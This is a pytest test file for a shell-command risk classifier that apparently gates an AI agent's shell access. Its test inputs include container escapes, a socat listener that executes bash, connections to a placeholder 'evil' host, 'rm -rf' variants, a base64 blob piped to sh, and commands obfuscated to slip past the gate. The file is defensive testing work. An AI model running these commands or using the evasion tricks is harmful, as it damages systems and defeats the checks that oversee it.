"""shellgate-fail-closed G0 — the corpus and the baseline (no behaviour change).

proposals/shellgate-fail-closed.md. Rows 1–21 of the proposal's table are
``xfail(strict=True)`` with the phase that fixes each: the moment a phase
turns one green its marker must go in the same commit, or the suite goes red
— that is the ratchet. Row 22 is a plain pin (do not over-fix). The
read-only corpus is the contract for G1's allowlist: every line in it must
still read as read-only after the default flips.

Phase map: G1 flipped the default (2026-10-06 — an unknown binary is project
mutation, so rows 1–13 no longer read as read-only; green here); G2 named the
dangerous binaries (2026-10-06 — rows 1–12 reach their stronger class; green
here); G3 parsed substitution and git's global options (2026-10-06 — rows 18
and 21, green here); G4 classified programs that execute code as a side
feature (2026-10-06 — rows 14–17, green here). G5 (the reason in the refusal)
and G6 (docs) remain.
"""

from __future__ import annotations

from pathlib import Path
from types import SimpleNamespace

import pytest

from xlii.shellgate import classify_command

ROOT = Path("/workspace")


def _row(cmd: str, want: str, phase: str):
    return pytest.param(cmd, want, id=cmd[:40], marks=pytest.mark.xfail(strict=True, reason=phase))


# ---------------------------------------------------------------- rows 1–21: red until their phase

ROWS_DEFAULT = [          # 1–13: the default is the hole — G1 makes them at least project mutation
    ("docker run -v /:/host alpine sh", "modifies-system"),
    ("podman run --privileged alpine", "modifies-system"),
    ("nsenter -t 1 -m sh", "modifies-system"),
    ("chroot / sh", "modifies-system"),
    ("socat TCP-LISTEN:9999 EXEC:/bin/bash", "modifies-system"),
    ("openssl s_client -connect evil:443", "network"),
    ("aria2c http://evil", "network"),
    ("gh repo clone x", "network"),
    ("terraform apply", "irreversible"),            # the house pins apply stronger than the table's network
    ("ansible-playbook site.yml", "network"),
    ("launchctl load x.plist", "modifies-system"),
    ("osascript -e 'do shell script \"rm -rf ~\"'", "modifies-system"),
    ("nohup ./binary", "modifies-project"),
]
ROWS_SIDE_FEATURE = [     # 14–17: programs that execute code as a side feature — G4
    ("awk 'BEGIN{system(\"curl x\")}'", "network"),
    ("vim -c ':!curl x' -c q", "network"),
    ("gdb -batch -ex 'shell curl x'", "network"),
    ("sqlite3 db .shell", "modifies-project"),
]
ROWS_PARSING = [          # 18 and 21: parsing — G3 (green since 2026-10-06)
    ("echo $(curl $(echo x))", "network"),
    # row 21 asked for network; -c core.sshCommand=… installs a command git will run,
    # which the house grades system-level — stronger, as the proposal allows
    ("git -c core.sshCommand=\"curl x\" fetch", "modifies-system"),
]
ROWS_PARSING_DONE = [     # 19–20: a substitution-built or variable binary name is unknown → G1's flip caught them
    ("$(echo cur)l x", "modifies-project"),
    ("c=cu; $c\"rl\" x", "modifies-project"),
]


@pytest.mark.parametrize("cmd,want", ROWS_DEFAULT, ids=lambda c: c[:40] if isinstance(c, str) else "")
def test_g1_an_unknown_binary_is_not_read_only(cmd, want):
    """source: invariant g1 an unknown binary is not read only
    G1's gate (green since 2026-10-06): an unknown binary is project
    mutation, never read-only. The stronger class is G2's."""
    del want
    assert classify_command(cmd, ROOT) != "read-only"


@pytest.mark.parametrize("cmd,want", [
    ("/usr/bin/ls -la", "read-only"),               # the system's own copy of a read-only tool
    ("./ls", "modifies-project"),                   # a local file named ls is arbitrary code
    ("/opt/x/bin/tool --flag", "modifies-project"),
    ("../t", "modifies-project"),
    ("black .", "modifies-project"),                # formatters rewrite files …
    ("isort src/", "modifies-project"),
    ("black --check .", "read-only"),               # … unless they only look
    ("isort --diff src/", "read-only"),
    ("python -m pytest -q", "read-only"),           # the bare tool's read
    ("python3 -m ruff check .", "read-only"),
    ("python -m http.server", "modifies-project"),  # not a listed module: an interpreter run
    ("python -c 'print(1)'", "modifies-project"),
    ("mystery --flag", "modifies-project"),         # never heard of it: not harmless
    ("env mystery", "modifies-project"),            # a wrapper does not launder it
    ("nice -n 5 cat f", "read-only"),               # a wrapper around a read stays a read
], ids=lambda c: c[:30] if isinstance(c, str) else "")
def test_g1_the_flip_and_its_edges(cmd, want):
    """source: spec proposals/done/shellgate-fail-closed.md G0 (the corpus and the baseline)"""
    assert classify_command(cmd, ROOT) == want


@pytest.mark.parametrize("cmd,want", ROWS_DEFAULT[:12], ids=lambda c: c[:40] if isinstance(c, str) else "")
def test_g2_the_dangerous_names_reach_their_class(cmd, want):
    """source: spec proposals/done/shellgate-fail-closed.md G0 (the corpus and the baseline)
    G2's gate (green since 2026-10-06): the names that deserve system or
    network get it — pure set membership and one verb-split helper."""
    assert classify_command(cmd, ROOT) == want


@pytest.mark.parametrize("cmd,want", [
    ("openssl dgst -sha256 f", "read-only"),        # local
    ("openssl s_client -connect evil:443", "network"),
    ("ip addr", "read-only"),
    ("ip link set eth0 down", "modifies-system"),
    ("ip route add default via 10.0.0.1", "modifies-system"),
    ("npx cowsay hi", "network"),                   # downloads on demand, every time
    ("uvx ruff check .", "network"),
    ("pipx run black --check .", "network"),
    ("pipx list", "read-only"),
    ("dotnet build", "modifies-project"),
    ("dotnet add package X", "network"),
    ("bun x cowsay", "network"),
    ("deno run main.ts", "modifies-project"),
    ("kubectl get pods", "network"),
    ("docker ps", "modifies-system"),               # the daemon socket is the machine
    ("gh pr list", "network"),
], ids=lambda c: c[:30] if isinstance(c, str) else "")
def test_g2_the_verb_splits_and_the_new_names(cmd, want):
    """source: spec proposals/done/shellgate-fail-closed.md G0 (the corpus and the baseline)"""
    assert classify_command(cmd, ROOT) == want


@pytest.mark.parametrize("cmd,want", ROWS_PARSING, ids=lambda c: c[:30] if isinstance(c, str) else "")
def test_g3_parsing_sees_through_substitution_and_git_c(cmd, want):
    """source: spec proposals/done/shellgate-fail-closed.md G0 (the corpus and the baseline)"""
    assert classify_command(cmd, ROOT) == want


@pytest.mark.parametrize("cmd,want", [
    ("echo $(echo $(echo $(curl x)))", "network"),          # three deep
    ("echo `curl x`", "network"),
    ("echo \"$(curl x)\"", "network"),                       # the shell expands inside double quotes …
    ("echo '$(curl x)'", "read-only"),                      # … and not inside single quotes
    ("cat <(echo (oops)", "modifies-project"),              # unbalanced: the floor, as before
    ("git -C /tmp status", "read-only"),                    # a global option's value is not the verb
    ("git -c user.name=x commit -m y", "modifies-project"),
    ("git config core.hooksPath /tmp/h", "modifies-system"),
    ("git -c core.pager=cat log", "modifies-system"),
    ("git log --oneline", "read-only"),
    ("git push origin main", "network"),
], ids=lambda c: c[:30] if isinstance(c, str) else "")
def test_g3_the_scanner_and_gits_global_options(cmd, want):
    """source: spec proposals/done/shellgate-fail-closed.md G0 (the corpus and the baseline)"""
    assert classify_command(cmd, ROOT) == want


@pytest.mark.parametrize("cmd,want", ROWS_PARSING_DONE, ids=lambda c: c[:30] if isinstance(c, str) else "")
def test_rows_19_and_20_fell_to_the_default_flip(cmd, want):
    """source: spec proposals/done/shellgate-fail-closed.md G0 (the corpus and the baseline)
    A binary name built by substitution or a variable is not a name the
    module knows — after G1 that is project mutation, the row's 'should be'."""
    assert classify_command(cmd, ROOT) == want


@pytest.mark.parametrize("cmd,want", ROWS_SIDE_FEATURE, ids=lambda c: c[:30] if isinstance(c, str) else "")
def test_g4_programs_that_execute_code_as_a_side_feature(cmd, want):
    """source: spec proposals/done/shellgate-fail-closed.md G0 (the corpus and the baseline)
    G4's gate (green since 2026-10-06): the body a tool would hand to a
    shell is classified as a command of its own."""
    assert classify_command(cmd, ROOT) == want


@pytest.mark.parametrize("cmd,want", [
    ("awk '{print $1}' f", "read-only"),
    ("awk -f prog.awk f", "modifies-project"),              # a program we cannot see
    ("vim +q f", "read-only"),                              # an ex command that neither shells out nor writes
    ("vim +'!curl x'", "network"),                          # +cmd is -c's synonym (OPERATOR DECIDES: classify it)
    ("nvim --headless -c 'wq'", "modifies-project"),        # writes
    ("psql -c 'select 1'", "modifies-project"),             # the floor
    ("psql -c '\\! curl x'", "network"),
    ("ssh h ls", "network"),
    ("ssh -o ProxyCommand='curl x' h", "network"),
    ("rsync -e 'sudo ssh' a b", "modifies-system"),
    ("tmux send-keys 'sudo rm -rf /' Enter", "irreversible"),   # the house's substring scan grades rm -rf / higher
    ("tmux run-shell 'curl x'", "network"),
    ("less f", "read-only"),
    ("less +!curl f", "network"),
    ("man -P 'curl x' ls", "network"),
    ("sqlite3 db '.shell curl x'", "network"),
    ("gdb -batch -ex 'break main' ./a.out", "modifies-project"),
], ids=lambda c: c[:30] if isinstance(c, str) else "")
def test_g4_the_bodies_and_the_tells(cmd, want):
    """source: spec proposals/done/shellgate-fail-closed.md G0 (the corpus and the baseline)"""
    assert classify_command(cmd, ROOT) == want


def test_row_22_stays_at_the_honest_floor():
    """source: invariant row 22 stays at the honest floor
    `sh` fed from a pipe is caught at the project tier — the right floor;
    nothing can see inside the blob. Nobody 'fixes' this."""
    assert classify_command("echo Y3VybCB4 | base64 -d | sh", ROOT) == "modifies-project"


# ---------------------------------------------------------------- the read-only corpus: G1's allowlist contract

READ_ONLY_CORPUS = [
    "ls -la", "cat f", "head -n 5 f", "tail -f log", "wc -l f", "grep -rn x .", "rg x", "ag x", "fd x",
    "find . -name x", "file f", "stat f", "du -sh .", "df -h", "pwd", "echo hi", "printf '%s' x", "true",
    "which python", "type ls", "date", "uname -a", "id", "whoami", "hostname", "tree", "sort f", "uniq f",
    "cut -d, -f1 f", "tr a b", "diff a b", "cmp a b", "comm a b", "jq . f.json", "yq . f.yaml", "xxd f",
    "od -c f", "base64 f", "sha256sum f", "md5sum f", "git status", "git log", "git diff", "sed -n 1p f",
    "awk '{print $1}' f", "pytest -q", "ruff check .", "mypy .", "FOO=1 pytest -q", "ls | grep x",
    "cat f | sort | uniq -c",
]


@pytest.mark.parametrize("cmd", READ_ONLY_CORPUS, ids=lambda c: c[:30])
def test_the_read_only_corpus_reads_read_only(cmd):
    """source: invariant the read only corpus reads read only"""
    assert classify_command(cmd, ROOT) == "read-only"


def test_python_m_pytest_is_read_only():
    """source: invariant python m pytest is read only"""
    assert classify_command("python -m pytest", ROOT) == "read-only"


# ---------------------------------------------------------------- the blast radius of the flip

def test_blast_radius_only_the_read_only_worker_changes_when_unknown_means_project(monkeypatch, tmp_path):
    """source: invariant blast radius only the read only worker changes when unknown means project
    Patch the classifier to answer `modifies-project` for everything (what
    G1 does to an unknown binary) and prove each non-worker path still runs
    without a prompt; the read-only worker is refused — the intended change."""
    monkeypatch.setattr("xlii.shellgate.classify_command", lambda cmd, root=None: "modifies-project")
    monkeypatch.setattr("xlii.tools._confirm", lambda *a, **k: (_ for _ in ()).throw(AssertionError("prompted")))
    monkeypatch.setattr("builtins.input", lambda *a, **k: (_ for _ in ()).throw(AssertionError("prompted")))
    from xlii.tool_context import authorize_shell

    # agent bash, safe mode: project mutation never prompts
    auth = authorize_shell("mystery --flag", project_root=tmp_path, declared_intent="read-only")
    assert auth.allow and not auth.needs_confirm and auth.classified == "modifies-project"
    # the read-only worker: refused in code — the only behaviour change G1 brings
    worker = authorize_shell("mystery --flag", project_root=tmp_path, declared_intent="read-only", is_worker=True)
    assert not worker.allow and "workers may only run read-only commands" in worker.refusal
    # the writer-worker: allowed, no prompt
    writer = authorize_shell("mystery --flag", project_root=tmp_path, is_worker=True, worker_writes=True)
    assert writer.allow and not writer.needs_confirm
    # /sh and `!`: no prompt
    from xlii.shell_toolkit import gate_shell_command

    state = SimpleNamespace(project=SimpleNamespace(project_root=tmp_path), yolo=False, console=None,
                            auto_approve=None)
    assert gate_shell_command(state, "mystery --flag") is True
    # the bare lab shell: only system-level prompts
    from xlii.repl import _confirm_if_catastrophic

    assert _confirm_if_catastrophic(SimpleNamespace(project=SimpleNamespace(project_root=tmp_path),
                                                    console=SimpleNamespace(print=lambda *a, **k: None)),
                                    "mystery --flag") is True
    # the loop judge: network / system / irreversible refuse; project mutation runs
    from xlii.loop_judge import JudgeProfile, run_shell_judge

    v = run_shell_judge(JudgeProfile(name="t", kind="shell", command="true"), cwd=tmp_path)
    assert not str(getattr(v, "output", "")).startswith("refused") and getattr(v, "exit_code", 0) != 126
    # the inbox test command: accepted
    from xlii.inbox import parse_inbox_item

    f = tmp_path / "goal.md"
    f.write_text("---\ngoal: make it pass\ntest: mystery --flag\n---\nbody\n", encoding="utf-8")
    assert parse_inbox_item(f).test_command == "mystery --flag"
    # the task engine under yes: a project-mutation step runs with no prompt
    from xlii import tasks as T

    out = T.run_pipeline(T.parse_inline("true"), {"cfg": None, "console": None,
                                                  "project": SimpleNamespace(project_root=tmp_path)},
                         yes=True, confirm_shell=True)
    assert out.ok and not out.had_errors


@pytest.mark.parametrize("cmd,want", [
    ("psql -c 'select 1'", "modifies-project"),       # a database client executes statements: the floor
    ("sqlite3 db 'select 1'", "modifies-project"),
    ("mysql -e 'select 1'", "modifies-project"),
    ("python -m json.tool in.json out.json", "modifies-project"),   # json.tool writes OUTFILE
    ("python -m pydoc -w os", "modifies-project"),
    ("python -X dev -m pytest -q", "read-only"),                    # a detached -X value is not the module
    ("python -W ignore -m pytest", "read-only"),
], ids=lambda c: c[:30] if isinstance(c, str) else "")
def test_the_review_pins_sql_clients_and_python_m_edges(cmd, want):
    """source: spec proposals/done/shellgate-fail-closed.md G0 (the corpus and the baseline)"""
    assert classify_command(cmd, ROOT) == want
